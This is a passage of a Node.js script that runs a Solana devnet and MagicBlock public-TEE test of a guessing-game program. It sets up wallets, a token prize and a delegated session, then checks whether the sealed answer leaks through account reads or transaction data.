/**
 * Devnet and public-TEE run for M3. Not the ClueRaid client.
 *
 * One phase per invocation, in this order:
 *   setup, privacy, seal, guess, sanitize, undelegate, inspect
 *
 * Every phase appends to evidence/run.json and saves raw RPC responses.
 * Auth tokens are never written to disk or printed.
 */
import { createRequire } from "node:module";
import { execFileSync } from "node:child_process";
import { createHash, randomBytes } from "node:crypto";
import { existsSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";

const require = createRequire(import.meta.url);
const web3 = require("@solana/web3.js");
const spl = require("@solana/spl-token");
const nacl = require("tweetnacl");
const bs58mod = require("bs58");
const sdk = require("@magicblock-labs/ephemeral-rollups-sdk");
const bs58 = bs58mod.default ?? bs58mod;

const {
  Connection,
  Keypair,
  PublicKey,
  SystemProgram,
  Transaction,
  TransactionInstruction,
  ComputeBudgetProgram,
} = web3;

const ROOT = join(dirname(fileURLToPath(import.meta.url)), "..");
// M3_RUN keeps a second run (its own Session and report) apart from the main one.
const EVIDENCE = join(ROOT, "evidence", process.env.M3_RUN || "");
const KEYS = join(ROOT, "keys");
mkdirSync(EVIDENCE, { recursive: true });
mkdirSync(KEYS, { recursive: true });

const DEVNET = "https://api.devnet.solana.com";
const TEE = "https://devnet-tee.magicblock.app";
const PROGRAM_ID = new PublicKey("DN5t3zumi2QprbGhH1WWq9jPRGoksZbf7V77EGkPYSSw");
const DELEGATION_PROGRAM = new PublicKey("DELeGGvXpWV2fqJUhqcF5ZSYMS4JTLjteaAMARRSaeSh");
const TEE_VALIDATOR = new PublicKey("MTEWGuqxUpYZGFJQcp8tLN7x5v9BSeoFHYWQQ3n3xzo");
const MAGIC_CONTEXT = new PublicKey("MagicContext1111111111111111111111111111111");
const MAGIC_PROGRAM = new PublicKey("Magic11111111111111111111111111111111111111");
const MAGIC_VAULT = new PublicKey("MagicVau1t999999999999999999999999999999999");
const PERMISSION_PROGRAM = new PublicKey("ACLseoPoyC3cBqoUtkbjZ4aDrkurZW86v19pXz2XQnp1");
const CLOCK = new PublicKey("SysvarC1ock11111111111111111111111111111111");
const TOKEN_PROGRAM = spl.TOKEN_PROGRAM_ID;
const ATA_PROGRAM = spl.ASSOCIATED_TOKEN_PROGRAM_ID;
const PRIZE = 1000n;
const DEADLINE_OFFSET_SEC = 3600n;
const DEFAULT_KEY = "11111111111111111111111111111111";
const SESSION_LENGTH = 627;

const idl = JSON.parse(readFileSync(join(ROOT, "target/idl/m3_sanitize.json"), "utf8"));
const IX = Object.fromEntries(
  idl.instructions.map((entry) => [entry.name, Buffer.from(entry.discriminator)]),
);
const ERR = Object.fromEntries(idl.errors.map((entry) => [entry.name, entry.code]));
const SESSION_DISCRIMINATOR = Buffer.from(
  idl.accounts.find((entry) => entry.name === "Session").discriminator,
);

const devnet = new Connection(DEVNET, "confirmed");
const RUN_FILE = join(EVIDENCE, "run.json");
const STATE_FILE = join(EVIDENCE, "state.json");
const report = existsSync(RUN_FILE)
  ? JSON.parse(readFileSync(RUN_FILE, "utf8"))
  : { programId: PROGRAM_ID.toBase58(), phases: {}, steps: [], tests: {} };
const state = existsSync(STATE_FILE) ? JSON.parse(readFileSync(STATE_FILE, "utf8")) : {};

const RESUME = process.argv.includes("--resume");

function flush() {
  writeFileSync(RUN_FILE, JSON.stringify(report, null, 2));
  writeFileSync(STATE_FILE, JSON.stringify(state, null, 2));
}

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function clean(value) {
  return String(value).replaceAll(/token=[^&\s"'\\]+/g, "token=REDACTED");
}

function u64(value) {
  const buffer = Buffer.alloc(8);
  buffer.writeBigUInt64LE(BigInt(value));
  return buffer;
}

function i64(value) {
  const buffer = Buffer.alloc(8);
  buffer.writeBigInt64LE(BigInt(value));
  return buffer;
}

function pda(seed, id) {
  return PublicKey.findProgramAddressSync([Buffer.from(seed), u64(id)], PROGRAM_ID);
}

function fileLabel(label) {
  return label.replaceAll(/[^a-z0-9]+/gi, "_").toLowerCase();
}

function save(name, value) {
  writeFileSync(join(EVIDENCE, name), JSON.stringify(value, null, 2));
  return name;
}

function loadKey(name, create) {
  const path = join(KEYS, `${name}.json`);
  if (!existsSync(path)) {
    if (!create) throw new Error(`missing key ${name}`);
    writeFileSync(path, JSON.stringify(Array.from(Keypair.generate().secretKey)), { mode: 0o600 });
  }
  return Keypair.fromSecretKey(Uint8Array.from(JSON.parse(readFileSync(path, "utf8"))));
}

const deployer = Keypair.fromSecretKey(
  Uint8Array.from(JSON.parse(readFileSync(`${process.env.HOME}/.config/solana/id.json`, "utf8"))),
);

function wallets(create = false) {
  return {
    creator: loadKey("creator", create),
    playerA: loadKey("player-a", create),
    playerB: loadKey("player-b", create),
    playerC: loadKey("player-c", create),
    playerD: loadKey("player-d", create),
    observer: loadKey("observer", create),
  };
}

// ---------------------------------------------------------------- markers

function markers() {
  return {
    answer: Buffer.from(state.markers.answer, "hex"),
    wrong: Buffer.from(state.markers.wrong, "hex"),
    decoy: Buffer.from(state.markers.decoy, "hex"),
  };
}

function scanBytes(data) {
  const { answer, wrong } = markers();
  const buffer = Buffer.from(data);
  return { answer: buffer.includes(answer), wrong: buffer.includes(wrong) };
}

function scanText(text) {
  const { answer, wrong } = markers();
  const has = (marker) =>
    text.includes(marker.toString("hex"))
    || text.includes(bs58.encode(marker))
    || text.includes(marker.toString("base64"))
    || text.includes(JSON.stringify(Array.from(marker)).slice(1, -1));
  return { answer: has(answer), wrong: has(wrong) };
}

function merge(a, b) {
  return { answer: a.answer || b.answer, wrong: a.wrong || b.wrong };
}

/** Scans one `getTransaction` result in json encoding: text forms, decoded instruction data, and log payloads. */
function scanTransaction(result) {
  let found = scanText(JSON.stringify(result));
  const datas = [];
  for (const ix of result?.transaction?.message?.instructions || []) {
    if (typeof ix.data === "string") datas.push(ix.data);
  }
  for (const group of result?.meta?.innerInstructions || []) {
    for (const ix of group.instructions || []) {
      if (typeof ix.data === "string") datas.push(ix.data);
    }
  }
  for (const data of datas) {
    try {
      found = merge(found, scanBytes(bs58.decode(data)));
    } catch {
      // not base58
    }
  }
  for (const line of result?.meta?.logMessages || []) {
    for (const token of String(line).split(/\s+/)) {
      if (token.length < 40) continue;
      found = merge(found, scanBytes(Buffer.from(token, "base64")));
    }
  }
  const returned = result?.meta?.returnData?.data?.[0];
  if (returned) found = merge(found, scanBytes(Buffer.from(returned, "base64")));
  return { found, instructionDataFields: datas.length };
}

// ---------------------------------------------------------------- rpc

async function rpc(url, method, params) {
  let last = null;
  for (let attempt = 0; attempt < 7; attempt += 1) {
    try {
      const res = await fetch(url, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ jsonrpc: "2.0", id: 1, method, params }),
      });
      if (res.status === 429) {
        last = { error: { message: "http 429" } };
        await sleep(1200 * (attempt + 1));
        continue;
      }
      const text = await res.text();
      try {
        return JSON.parse(text);
      } catch {
        return { error: { message: clean(`http ${res.status}: ${text.slice(0, 300)}`) } };
      }
    } catch (error) {
      last = { error: { message: clean(error?.message || error) } };
      await sleep(1000 * (attempt + 1));
    }
  }
  return last;
}

async function clockUnix() {
  const info = await devnet.getAccountInfo(CLOCK);
  if (!info) throw new Error("clock sysvar missing");
  return info.data.readBigInt64LE(32);
}

function anchorError(logs) {
  const lines = Array.isArray(logs) ? logs : [];
  return {
    errorCode: lines.find((line) => line.includes("Error Code:")) || null,
    errorNumber: lines.find((line) => line.includes("Error Number:")) || null,
    custom: lines.find((line) => line.includes("custom program error")) || null,
  };
}

function instruction(name, data, accountMap) {
  const accounts = idl.instructions.find((entry) => entry.name === name).accounts;
  const keys = accounts.map((account) => {
    const pubkey = accountMap[account.name];
    if (!pubkey) throw new Error(`${name} is missing account ${account.name}`);
    return {
      pubkey,
      isSigner: Boolean(account.signer),
      isWritable: Boolean(account.writable),
    };
  });
  return new TransactionInstruction({ programId: PROGRAM_ID, keys, data });
}

/** Lands a transaction on devnet and reads it back. Confirm errors are not treated as "not sent". */
async function l1Submit(label, feePayer, ixs, expectOk, extraSigners = []) {
  let lastError = null;
  for (let attempt = 1; attempt <= 5; attempt += 1) {
    const tx = new Transaction().add(
      ComputeBudgetProgram.setComputeUnitLimit({ units: 1_400_000 }),
      ...ixs,
    );
    const { blockhash, lastValidBlockHeight } = await devnet.getLatestBlockhash("confirmed");
    tx.recentBlockhash = blockhash;
    tx.feePayer = feePayer.publicKey;
    tx.sign(feePayer, ...extraSigners);
    try {
      const signature = await devnet.sendRawTransaction(tx.serialize(), {
        skipPreflight: true,
        maxRetries: 5,
      });
      try {
        await devnet.confirmTransaction({ signature, blockhash, lastValidBlockHeight }, "confirmed");
      } catch (confirmError) {
        const text = JSON.stringify(confirmError) + String(confirmError?.message || "");
        if (text.includes("block height exceeded") || text.includes("Blockhash not found")) {
          throw confirmError;
        }
      }
      let fetched = null;
      for (let look = 0; look < 12; look += 1) {
        const response = await rpc(DEVNET, "getTransaction", [
          signature,
          { encoding: "json", commitment: "confirmed", maxSupportedTransactionVersion: 1 },
        ]);
        fetched = response?.result || null;
        if (fetched) break;
        await sleep(1500);
      }
      if (!fetched) throw new Error(`transaction ${signature} was not found`);
      const file = save(`tx_l1_${fileLabel(label)}.json`, fetched);
      const logs = fetched?.meta?.logMessages || [];
      const err = fetched?.meta?.err ?? null;
      const row = {
        layer: "devnet",
        label,
        signature,
        slot: fetched?.slot ?? null,
        ok: err == null,
        err,
        ...anchorError(logs),
        file,
        logs: logs.slice(0, 60),
      };
      report.steps.push(row);
      flush();
      console.log(row.ok ? "OK  " : "FAIL", "L1 ", label, signature, row.errorCode || JSON.stringify(row.err));
      if (expectOk !== row.ok) throw new Error(`${label} expected ok=${expectOk} but ok=${row.ok}`);
      return row;
    } catch (error) {
      lastError = error;
      const text = String(error?.message || error);
      if (text.includes("expected ok=")) throw error;
      console.log("RETRY", label, attempt, clean(text).slice(0, 180));
      await sleep(1500 * attempt);
    }
  }
  throw lastError;
}

// ---------------------------------------------------------------- tee

async function reader(name, keypair) {
  if (!keypair) {
    return { name, url: TEE, connection: new Connection(TEE, "confirmed"), authed: false, address: null };
  }
  const { token, expiresAt } = await sdk.getAuthToken(
    TEE,
    keypair.publicKey,
    async (message) => nacl.sign.detached(message, keypair.secretKey),
  );
  const url = `${TEE}?token=${encodeURIComponent(token)}`;
  return {
    name,
    url,
    connection: new Connection(url, "confirmed"),
    authed: true,
    address: keypair.publicKey.toBase58(),
    expiresAt,
  };
}

async function readers(w) {
  const programKey = Keypair.fromSecretKey(
    Uint8Array.from(JSON.parse(readFileSync(join(ROOT, "target/deploy/m3_sanitize-keypair.json"), "utf8"))),
  );
  const list = {
    bare: await reader("bare", null),
    observer: await reader("observer", w.observer),
    creator: await reader("creator", w.creator),
    playerA: await reader("playerA", w.playerA),
    playerB: await reader("playerB", w.playerB),
    playerC: await reader("playerC", w.playerC),
    playerD: await reader("playerD", w.playerD),
    deployer: await reader("deployer", deployer),
  };
  try {
    list.programKey = await reader("programKey", programKey);
  } catch (error) {
    report.programKeyAuthError = clean(error?.message || error).slice(0, 300);
  }
  return list;
}

/** Reads one account through every reader. Stores bytes only when a reader can see them. */
async function readAll(label, list, pubkey, keepHex) {
  const rows = {};
  for (const [name, entry] of Object.entries(list)) {
    const response = await rpc(entry.url, "getAccountInfo", [
      pubkey.toBase58(),
      { encoding: "base64", commitment: "confirmed" },
    ]);
    if (response?.error) {
      rows[name] = { visible: false, error: clean(response.error.message || JSON.stringify(response.error)).slice(0, 200) };
      continue;
    }
    const value = response?.result?.value;
    if (!value) {
      rows[name] = { visible: false };
      continue;
    }
    const data = Buffer.from(value.data[0], "base64");
    rows[name] = {
      visible: true,
      owner: value.owner,
      lamports: value.lamports,
      dataLength: data.length,
      contains: state.markers ? scanBytes(data) : null,
      dataHex: keepHex ? data.toString("hex") : undefined,
    };
  }
  const row = { label, account: pubkey.toBase58(), readers: rows };
  report.reads = report.reads || [];
  report.reads.push(row);
  flush();
  console.log(
    "READ", label,
    Object.entries(rows).map(([name, entry]) => `${name}=${entry.visible ? `len${entry.dataLength}${entry.contains?.answer ? "!ANSWER" : ""}${entry.contains?.wrong ? "!WRONG" : ""}` : "none"}`).join(" "),
  );
  return row;
}

/** Fetches one transaction through every reader and scans whatever comes back. */
async function inspectAll(label, list, signature) {
  const rows = {};
  for (const [name, entry] of Object.entries(list)) {
    const response = await rpc(entry.url, "getTransaction", [
      signature,
      { encoding: "json", commitment: "confirmed", maxSupportedTransactionVersion: 1 },
    ]);
    if (response?.error) {
      rows[name] = { found: false, error: clean(response.error.message || JSON.stringify(response.error)).slice(0, 200) };
      continue;
    }
    const result = response?.result;
    if (!result) {
      rows[name] = { found: false };
      continue;
    }
    const scan = scanTransaction(result);
    rows[name] = {
      found: true,
      version: result.version ?? null,
      err: result.meta?.err ?? null,
      logCount: (result.meta?.logMessages || []).length,
      logs: (result.meta?.logMessages || []).slice(0, 20),
      instructionDataFields: scan.instructionDataFields,
      contains: scan.found,
      file: save(`tee_tx_${fileLabel(label)}_${name}.json`, result),
    };
  }
  const row = { label, signature, readers: rows };
  report.txInspections = report.txInspections || [];
  report.txInspections.push(row);
  flush();
  console.log(
    "TXIN", label,
    Object.entries(rows).map(([name, entry]) => `${name}=${entry.found ? `found,logs${entry.logCount}${entry.contains.answer ? "!ANSWER" : ""}${entry.contains.wrong ? "!WRONG" : ""}` : "none"}`).join(" "),
  );
  return row;
}

async function buildTeeTx(entry, feePayer, ixs, extraSigners = []) {
  const tx = new Transaction().add(...ixs);
  const { blockhash, lastValidBlockHeight } = await entry.connection.getLatestBlockhash("confirmed");
  tx.recentBlockhash = blockhash;
  tx.feePayer = feePayer.publicKey;
  tx.sign(feePayer, ...extraSigners);
  return { tx, blockhash, lastValidBlockHeight, signature: bs58.encode(tx.signature) };
}

/**
 * Sends to the TEE with the default preflight, as the earlier probes did.
 * A rejected call surfaces to the client as a preflight error. The TEE still
 * lists the signature, with its error, in the submitter's history, so
 * `landed: false` here means only "the client was told it was rejected".
 *
 * With --resume, a step already recorded as passing is not sent again.
 */
async function teeSend(label, entry, feePayer, ixs, expect) {
  if (RESUME) {
    const done = report.steps.find((step) => step.layer === "tee" && step.label === label && step.pass);
    if (done) {
      console.log("KEPT", "TEE", label, done.signature);
      return done;
    }
  }
  const row = { layer: "tee", label, sender: entry.name, feePayer: feePayer.publicKey.toBase58() };
  try {
    const built = await buildTeeTx(entry, feePayer, ixs);
    row.signature = built.signature;
    await entry.connection.sendRawTransaction(built.tx.serialize());
    let status = null;
    try {
      const confirmed = await entry.connection.confirmTransaction(
        { signature: built.signature, blockhash: built.blockhash, lastValidBlockHeight: built.lastValidBlockHeight },
        "confirmed",
      );
      status = confirmed?.value ?? null;
      row.confirm = "subscription";
    } catch (confirmError) {
      row.confirmError = clean(confirmError?.message || confirmError).slice(0, 200);
    }
    if (!status) {
      for (let look = 0; look < 20 && !status; look += 1) {
        const response = await rpc(entry.url, "getSignatureStatuses", [[built.signature], { searchTransactionHistory: true }]);
        status = response?.result?.value?.[0] ?? null;
        if (!status) await sleep(1000);
      }
      row.confirm = "polled";
    }
    if (!status) {
      row.ok = false;
      row.landed = "unknown";
      row.message = "no status returned for the signature";
    } else {
      row.ok = status.err == null;
      row.landed = true;
      row.err = status.err ?? null;
      row.slot = status.slot ?? null;
    }
  } catch (error) {
    row.ok = false;
    row.landed = false;
    row.message = clean(error?.message || error).slice(0, 700);
    const logs = error?.logs || error?.transactionLogs || null;
    row.logs = Array.isArray(logs) ? logs.slice(0, 40) : null;
    Object.assign(row, anchorError(row.logs));
  }

  if (expect === "ok") {
    row.pass = row.ok === true;
  } else {
    const code = ERR[expect];
    const hex = `0x${code.toString(16)}`;
    const text = `${row.message || ""} ${JSON.stringify(row.logs || [])} ${JSON.stringify(row.err || "")}`;
    row.expectedError = `${expect} (${code}, ${hex})`;
    row.matchedByName = text.includes(expect);
    row.matchedByCode = text.includes(hex) || text.includes(`"Custom":${code}`) || text.includes(`Custom(${code})`);
    row.pass = row.ok === false && (row.matchedByName || row.matchedByCode);
  }
  report.steps.push(row);
  flush();
  console.log(
    row.pass ? "PASS" : "MISS", "TEE", label,
    row.ok ? row.signature : `${row.errorCode || row.message || JSON.stringify(row.err)}`.slice(0, 220),
  );
  return row;
}

async function teeSimulate(label, entry, feePayer, ixs) {
  if (RESUME) {
    const done = (report.simulations || []).find((item) => item.label === label);
    if (done) {
      console.log("KEPT", "SIM", label);
      return done;
    }
  }
  const row = { layer: "tee-simulate", label, sender: entry.name };
  try {
    const built = await buildTeeTx(entry, feePayer, ixs);
    const response = await rpc(entry.url, "simulateTransaction", [
      built.tx.serialize().toString("base64"),
      { encoding: "base64", sigVerify: true, commitment: "confirmed" },
    ]);
    if (response?.error) {
      row.rpcError = clean(response.error.message || JSON.stringify(response.error)).slice(0, 300);
    } else {
      const value = response?.result?.value || {};
      row.err = value.err ?? null;
      row.unitsConsumed = value.unitsConsumed ?? null;
      row.logs = value.logs ?? null;
      row.returnData = value.returnData ?? null;
      Object.assign(row, anchorError(row.logs));
    }
  } catch (error) {
    row.rpcError = clean(error?.message || error).slice(0, 300);
  }
  report.simulations = report.simulations || [];
  report.simulations.push(row);
  flush();
  console.log("SIM ", label, JSON.stringify({ err: row.err, units: row.unitsConsumed, logs: row.logs, rpcError: row.rpcError }).slice(0, 400));
  return row;
}

// ---------------------------------------------------------------- instructions

function sessionKey() {
  return new PublicKey(state.addresses.session);
}

function permissionKey() {
  return sdk.permissionPdaFromAccount(sessionKey());
}

function permissionIx(name, creator) {
  return instruction(name, IX[name], {
    creator,
    session: sessionKey(),
    permission: permissionKey(),
    permission_program: PERMISSION_PROGRAM,
    magic_vault: MAGIC_VAULT,
    magic_program: MAGIC_PROGRAM,
  });
}

function sealIx(creator, answer) {
  return instruction("seal_answer", Buffer.concat([IX.seal_answer, answer]), {
    creator,
    session: sessionKey(),
    permission: permissionKey(),
    magic_context: MAGIC_CONTEXT,
    magic_program: MAGIC_PROGRAM,
  });
}

function guessIx(player, guess) {
  return instruction("submit_guess", Buffer.concat([IX.submit_guess, guess]), {
    player,
    session: sessionKey(),
    magic_context: MAGIC_CONTEXT,
    magic_program: MAGIC_PROGRAM,
  });
}

function sanitizeIx(payer) {
  return instruction("sanitize", IX.sanitize, {
    payer,
    session: sessionKey(),
    magic_context: MAGIC_CONTEXT,
    magic_program: MAGIC_PROGRAM,
  });
}

function undelegateIx(payer) {
  return instruction("undelegate", IX.undelegate, {
    payer,
    session: sessionKey(),
    magic_program: MAGIC_PROGRAM,
    magic_context: MAGIC_CONTEXT,
  });
}

function decodeSession(data) {
  const buffer = Buffer.from(data);
  const attempts = [];
  for (let index = 0; index < 16; index += 1) {
    attempts.push(new PublicKey(buffer.subarray(113 + index * 32, 145 + index * 32)).toBase58());
  }
  return {
    discriminatorOk: buffer.subarray(0, 8).equals(SESSION_DISCRIMINATOR),
    challengeId: buffer.readBigUInt64LE(8).toString(),
    creator: new PublicKey(buffer.subarray(16, 48)).toBase58(),
    status: buffer[48],
    winner: new PublicKey(buffer.subarray(49, 81)).toBase58(),
    answerHex: buffer.subarray(81, 113).toString("hex"),
    answerIsZero: buffer.subarray(81, 113).every((byte) => byte === 0),
    attempts: attempts.filter((key) => key !== DEFAULT_KEY),
    unusedAttemptSlotsAreDefault: attempts.slice(buffer[625]).every((key) => key === DEFAULT_KEY),
    attemptCount: buffer[625],
    bump: buffer[626],
  };
}

function sessionImage({ creator, status, winner, answer, attempts, bump }) {
  const buffer = Buffer.alloc(SESSION_LENGTH);
  SESSION_DISCRIMINATOR.copy(buffer, 0);
  u64(state.challengeId).copy(buffer, 8);
  creator.toBuffer().copy(buffer, 16);
  buffer[48] = status;
  winner.toBuffer().copy(buffer, 49);
  answer.copy(buffer, 81);
  attempts.forEach((key, index) => key.toBuffer().copy(buffer, 113 + index * 32));
  buffer[625] = attempts.length;
  buffer[626] = bump;
  return buffer;
}

function decodeChallenge(data) {
  const buffer = Buffer.from(data);
  let offset = 8;
  const challengeId = buffer.readBigUInt64LE(offset); offset += 8;
  const creator = new PublicKey(buffer.subarray(offset, offset + 32)); offset += 32;
  const mint = new PublicKey(buffer.subarray(offset, offset + 32)); offset += 32;
  const vault = new PublicKey(buffer.subarray(offset, offset + 32)); offset += 32;
  const expiresAt = buffer.readBigInt64LE(offset); offset += 8;
  const prize = buffer.readBigUInt64LE(offset); offset += 8;
  const clueLen = buffer.readUInt32LE(offset); offset += 4;
  const clue = buffer.subarray(offset, offset + clueLen).toString("utf8"); offset += clueLen;
  const status = buffer[offset]; offset += 1;
  const winner = new PublicKey(buffer.subarray(offset, offset + 32)); offset += 32;
  const session = new PublicKey(buffer.subarray(offset, offset + 32)); offset += 32;
  const rentPayer = new PublicKey(buffer.subarray(offset, offset + 32)); offset += 32;
  const rollback = buffer[offset]; offset += 1;
  const bump = buffer[offset];
  return {
    challengeId: challengeId.toString(),
    creator: creator.toBase58(),
    mint: mint.toBase58(),
    vault: vault.toBase58(),
    expiresAt: expiresAt.toString(),
    prize: prize.toString(),
    clue,
    status,
    winner: winner.toBase58(),
    session: session.toBase58(),
    rentPayer: rentPayer.toBase58(),
    rollback,
    bump,
  };
}

async function l1View(label) {
  const names = {
    challenge: new PublicKey(state.addresses.challenge),
    session: sessionKey(),
    vault: new PublicKey(state.addresses.vault),
    creatorAta: new PublicKey(state.addresses.creatorAta),
    delegationRecord: sdk.delegationRecordPdaFromDelegatedAccount(sessionKey()),
    delegationMetadata: sdk.delegationMetadataPdaFromDelegatedAccount(sessionKey()),
    commitState: sdk.commitStatePdaFromDelegatedAccount(sessionKey()),
    commitRecord: sdk.commitRecordPdaFromDelegatedAccount(sessionKey()),
    undelegateBuffer: sdk.undelegateBufferPdaFromDelegatedAccount(sessionKey()),
    delegateBuffer: sdk.delegateBufferPdaFromDelegatedAccountAndOwnerProgram(sessionKey(), PROGRAM_ID),
    permission: permissionKey(),
  };
  const keys = Object.values(names);
  const infos = await devnet.getMultipleAccountsInfo(keys, "confirmed");
  const rows = {};
  Object.keys(names).forEach((name, index) => {
    const info = infos[index];
    const row = {
      address: keys[index].toBase58(),
      exists: Boolean(info),
      owner: info ? info.owner.toBase58() : null,
      lamports: info ? info.lamports : 0,
      dataLength: info ? info.data.length : 0,
    };
    if (info && state.markers) row.contains = scanBytes(info.data);
    if (info && info.owner.equals(TOKEN_PROGRAM)) {
      const parsed = spl.unpackAccount(keys[index], info);
      row.tokenAmount = parsed.amount.toString();
      row.tokenAuthority = parsed.owner.toBase58();
      row.tokenDelegate = parsed.delegate ? parsed.delegate.toBase58() : null;
      row.mint = parsed.mint.toBase58();
    }
    if (info && name === "challenge") row.challenge = decodeChallenge(info.data);
    if (info && name === "session" && info.data.length === SESSION_LENGTH) {
      row.sessionDecoded = decodeSession(info.data);
      row.dataHex = info.data.toString("hex");
    }
    if (info && ["delegationRecord", "delegationMetadata", "commitState", "commitRecord", "undelegateBuffer"].includes(name)) {
      row.dataHex = info.data.toString("hex");
    }
    if (info && name === "delegationRecord") {
      row.recordAuthority = new PublicKey(info.data.subarray(8, 40)).toBase58();
      row.recordOwner = new PublicKey(info.data.subarray(40, 72)).toBase58();
    }
    rows[name] = row;
  });
  report.l1Views = report.l1Views || {};
  report.l1Views[label] = rows;
  flush();
  return rows;
}

// ---------------------------------------------------------------- phases

async function setup() {
  const w = wallets(true);
  report.versions = {
    solana: execFileSync("solana", ["--version"], { encoding: "utf8" }).trim(),
    rustc: execFileSync("rustc", ["--version"], { encoding: "utf8" }).trim(),
    node: process.version,
    web3: JSON.parse(readFileSync(join(ROOT, "client/node_modules/@solana/web3.js/package.json"), "utf8")).version,
    splToken: JSON.parse(readFileSync(join(ROOT, "client/node_modules/@solana/spl-token/package.json"), "utf8")).version,
    sdk: JSON.parse(readFileSync(join(ROOT, "client/node_modules/@magicblock-labs/ephemeral-rollups-sdk/package.json"), "utf8")).version,
    bs58: JSON.parse(readFileSync(join(ROOT, "client/node_modules/bs58/package.json"), "utf8")).version,
    tweetnacl: JSON.parse(readFileSync(join(ROOT, "client/node_modules/tweetnacl/package.json"), "utf8")).version,
  };
  report.wallets = {
    deployer: deployer.publicKey.toBase58(),
    creator: w.creator.publicKey.toBase58(),
    playerA: w.playerA.publicKey.toBase58(),
    playerB: w.playerB.publicKey.toBase58(),
    playerC: w.playerC.publicKey.toBase58(),
    playerD: w.playerD.publicKey.toBase58(),
    observer: w.observer.publicKey.toBase58(),
  };
  const distinct = new Set(Object.values(report.wallets));
  if (distinct.size !== Object.keys(report.wallets).length) throw new Error("wallets are not distinct");
  report.instructionNames = idl.instructions.map((entry) => entry.name).sort();
  report.tests.minimum_instruction_set = {
    expected: "no finalize, claim, refund, or standalone delegate instruction",
    actual: report.instructionNames,
    pass: JSON.stringify(report.instructionNames) === JSON.stringify([
      "init_permission",
      "initialize_and_delegate",
      "process_undelegation",
      "sanitize",
      "seal_answer",
      "set_private",
      "submit_guess",
      "undelegate",
    ]),
  };
  flush();

  const targets = [
    [w.creator, 20_000_000],
    [w.playerA, 3_000_000],
    [w.playerB, 3_000_000],
    [w.playerC, 3_000_000],
    [w.playerD, 3_000_000],
  ];
  const transfers = [];
  for (const [keypair, lamports] of targets) {
    const balance = await devnet.getBalance(keypair.publicKey);
    if (balance < lamports) {
      transfers.push(SystemProgram.transfer({
        fromPubkey: deployer.publicKey,
        toPubkey: keypair.publicKey,
        lamports: lamports - balance,
      }));
    }
  }
  if (transfers.length) await l1Submit("fund test wallets", deployer, transfers, true);

  if (!state.markers) {
    state.markers = {
      answer: randomBytes(32).toString("hex"),
      wrong: randomBytes(32).toString("hex"),
      decoy: randomBytes(32).toString("hex"),
    };
    flush();
  }
  report.markers = {
    note: "Random 32-byte test values. `decoy` is used for calls that are expected to be rejected.",
    answerSha256: createHash("sha256").update(markers().answer).digest("hex"),
    wrongSha256: createHash("sha256").update(markers().wrong).digest("hex"),
    decoySha256: createHash("sha256").update(markers().decoy).digest("hex"),
  };

  const mintKey = loadKey("mint", true);
  const mint = mintKey.publicKey;
  if (!(await devnet.getAccountInfo(mint))) {
    await spl.createMint(devnet, w.creator, w.creator.publicKey, null, 0, mintKey);
  }
  const creatorAta = await spl.getOrCreateAssociatedTokenAccount(devnet, w.creator, mint, w.creator.publicKey);
  if (!state.minted) {
    await spl.mintTo(devnet, w.creator, mint, creatorAta.address, w.creator, PRIZE);
    state.minted = true;
    flush();
  }

  if (!state.challengeId) {
    state.challengeId = Date.now().toString();
    const now = await clockUnix();
    state.expiresAt = (now + DEADLINE_OFFSET_SEC).toString();
    state.clockAtStart = now.toString();
  }
  const id = BigInt(state.challengeId);
  const [challenge] = pda("challenge", id);
  const [session, sessionBump] = pda("session", id);
  const [vaultAuthority] = pda("vault", id);
  const vault = spl.getAssociatedTokenAddressSync(mint, vaultAuthority, true);
  state.sessionBump = sessionBump;
  state.addresses = {
    mint: mint.toBase58(),
    creatorAta: creatorAta.address.toBase58(),
    challenge: challenge.toBase58(),
    session: session.toBase58(),
    vaultAuthority: vaultAuthority.toBase58(),
    vault: vault.toBase58(),
    permission: sdk.permissionPdaFromAccount(session).toBase58(),
    delegationRecord: sdk.delegationRecordPdaFromDelegatedAccount(session).toBase58(),
    delegationMetadata: sdk.delegationMetadataPdaFromDelegatedAccount(session).toBase58(),
    delegateBuffer: sdk.delegateBufferPdaFromDelegatedAccountAndOwnerProgram(session, PROGRAM_ID).toBase58(),
    commitState: sdk.commitStatePdaFromDelegatedAccount(session).toBase58(),
    commitRecord: sdk.commitRecordPdaFromDelegatedAccount(session).toBase58(),
    undelegateBuffer: sdk.undelegateBufferPdaFromDelegatedAccount(session).toBase58(),
  };
  report.challengeId = state.challengeId;
  report.expiresAt = state.expiresAt;
  report.addresses = state.addresses;
  flush();

  const before = await l1View("before_init");
  const clue = Buffer.from("m3-sanitize-probe");
  const clueLen = Buffer.alloc(4);
  clueLen.writeUInt32LE(clue.length);
  const data = Buffer.concat([
    IX.initialize_and_delegate,
    u64(id),
    i64(BigInt(state.expiresAt)),
    u64(PRIZE),
    clueLen,
    clue,
  ]);
  const initRow = await l1Submit(
    "initialize_and_delegate",
    w.creator,
    [instruction("initialize_and_delegate", data, {
      creator: w.creator.publicKey,
      challenge,
      buffer_session: sdk.delegateBufferPdaFromDelegatedAccountAndOwnerProgram(session, PROGRAM_ID),
      delegation_record_session: sdk.delegationRecordPdaFromDelegatedAccount(session),
      delegation_metadata_session: sdk.delegationMetadataPdaFromDelegatedAccount(session),
      session,
      vault_authority: vaultAuthority,
      creator_token: creatorAta.address,
      vault,
      mint,
      validator: TEE_VALIDATOR,
      token_program: TOKEN_PROGRAM,
      associated_token_program: ATA_PROGRAM,
      system_program: SystemProgram.programId,
      owner_program: PROGRAM_ID,
      delegation_program: DELEGATION_PROGRAM,
    })],
    true,
  );
  state.signatures = { ...(state.signatures || {}), init: initRow.signature };
  const after = await l1View("after_init");
  const rentSession = await devnet.getMinimumBalanceForRentExemption(SESSION_LENGTH);
  const openImage = sessionImage({
    creator: w.creator.publicKey,
    status: 0,
    winner: PublicKey.default,
    answer: Buffer.alloc(32),
    attempts: [],
    bump: sessionBump,
  });
  report.tests.A_atomic_init = {
    expected: "one L1 transaction creates Challenge, Session, and vault, moves the prize, and delegates Session to the public TEE",
    signature: initRow.signature,
    slot: initRow.slot,
    before: {
      challengeExists: before.challenge.exists,
      sessionExists: before.session.exists,
      vaultExists: before.vault.exists,
      creatorTokens: before.creatorAta.tokenAmount,
    },
    after: {
      challengeOwner: after.challenge.owner,
      challengeStatus: after.challenge.challenge?.status,
      challengeWinner: after.challenge.challenge?.winner,
      sessionOwner: after.session.owner,
      sessionLength: after.session.dataLength,
